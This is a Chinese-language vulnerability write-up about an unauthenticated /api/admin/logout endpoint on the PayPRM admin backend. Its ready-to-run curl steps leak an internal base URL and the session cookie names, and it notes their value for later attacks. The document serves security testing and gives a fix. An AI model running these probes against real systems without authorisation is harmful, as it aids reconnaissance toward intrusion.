# PayPRM 后台 /api/admin/logout 落在鉴权中间件 matcher 精确路径之外

## 适用场景 / 这条能干什么

Next.js（或同类路由级 middleware）后台把鉴权写成 `matcher`：

```js
matcher: ['/api/admin/:path*', ...]
```

若 matcher 又用**精确字符串**排除了某个端点（常见于「登出接口不需要登录」的写法），
该端点会整条漏出鉴权层。

本例 `admin.<主域>` 的 `/api/admin/*` 全部 401，唯独 `/api/admin/logout` 可达；
`POST` 后服务端 303 回显内部监听地址 `https://localhost:3000/login?logout=1`，
并下发清除 `payprm_admin_session` / `admin_token` 两个会话 Cookie。

**只构成信息泄露**：泄露内部 baseURL、后台 Cookie 名与属性、登出入口路径。
不足以登出他人（无会话时是空操作），也不是开放重定向 / SSRF。

## 前置条件

- 零账号、零 Cookie、零 Authorization。
- `curl -sk --noproxy '*'` 直连（走代理会改出口 IP，可能得到不同响应）。
- 桌面浏览器 UA。

## 步骤 0：前缀基线（先证明 /api/admin/* 正常受保护）

```bash
for p in orders users cards stats login; do
  curl -sk --noproxy '*' -o /dev/null -w "$p %{http_code} %{size_download}\n" \
    "https://admin.<主域>/api/admin/$p"
done
# 期望全部 401 / 42B {"success":false,"message":"Unauthorized"}

# 随机路径也必须 401（证明 401 是前缀 catch-all，不是路由存在性 oracle）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "https://admin.<主域>/api/admin/zzq-random-9f3kq"
# 期望 401。若回 404，说明 401 本身才是 oracle，本条判据必须重写
```

## 步骤 1：精确路径差分（定位 matcher 缺口）

```bash
curl -sk --noproxy '*' -D - -o /dev/null "https://admin.<主域>/api/admin/logout"
# 期望 405 / 0B，且没有 Unauthorized JSON 体

curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "https://admin.<主域>/api/admin/logout/zzq"   # 401
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "https://admin.<主域>/api/admin/zzq/logout"   # 401
```

子路径 / 前后缀仍 401，只有精确 `/api/admin/logout` 变 405
→ matcher 里用了**精确条目**排除，不是前缀通配差异。

## 步骤 2：POST 取泄露（主判据）

```bash
curl -sk --noproxy '*' -D - -o /dev/null -X POST \
  "https://admin.<主域>/api/admin/logout" -H 'Content-Length: 0'
# 期望：
# HTTP/2 303
# location: https://localhost:3000/login?logout=1
# set-cookie: payprm_admin_session=; Path=/; Expires=Thu, 01 Jan 1970 00:00:00 GMT;
#             Max-Age=0; Secure; HttpOnly; SameSite=strict
# set-cookie: admin_token=; Path=/; Expires=Thu, 01 Jan 1970 00:00:00 GMT;
#             Max-Age=0; Secure; HttpOnly; SameSite=strict
```

判据三件套：303 + `localhost:3000` + 两条清 Cookie（含 Cookie 名与属性）。

## 步骤 3：对照（排除「请求回显」和「整站兜底」）

```bash
curl -sk --noproxy '*' -D - -o /dev/null "https://admin.<主域>/orders"
# 期望 307，location: https://admin.<主域>/login（公网域名，不是 localhost）

curl -sk --noproxy '*' -D - -o /dev/null "https://admin.<主域>/zzq-random-9f3kq"
# 期望 404 / 9B "Not Found"
```

说明 `localhost:3000` 是服务端自身 baseURL / req.url 拼出的固定值，
不是请求参数回显；也不是全站 200/303 兜底。

## 影响与定性（别夸大）

- 泄露：内部源站监听地址（`localhost:3000`）、后台会话 Cookie 名与安全属性
  （`payprm_admin_session` / `admin_token`，Secure/HttpOnly/SameSite=strict）、
  登出入口路径与登录页路由。
- **不构成**：未授权登出他人（无 Cookie 时服务端只清空当前请求的空会话，属空操作）、
  开放重定向（Location 是字面量固定值，不受请求控制）、
  SSRF（没有服务端出站请求）。
- 价值：为后续打后台提供准确的内部端口与 Cookie 名；
  若后续出现会话伪造 / 固定类问题，可据此精准构造。不要单独把本条升级成 high。

## 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 全部 401，包括 logout | matcher 已修，或缺精确排除；本条不成立 |
| 随机路径 404 而非 401 | 鉴权不是前缀 catch-all；先重建 oracle 再判 |
| 走代理后 403 / 挑战页 | 改用 `--noproxy '*'` 直连 |
| 303 但 Location 是公网域名 | 服务端配了外部 baseURL；仍可看 Set-Cookie 名，但源站地址不泄露 |
| 试图用它登出别人 | 无会话 Cookie 时是空操作，不是漏洞点 |

## 修复方向

把 `/api/admin/logout` 从 matcher 的排除项里去掉（或改为只在已认证分支内处理），
登出用相对路径 / 公网域名重定向，不要回显内部 baseURL。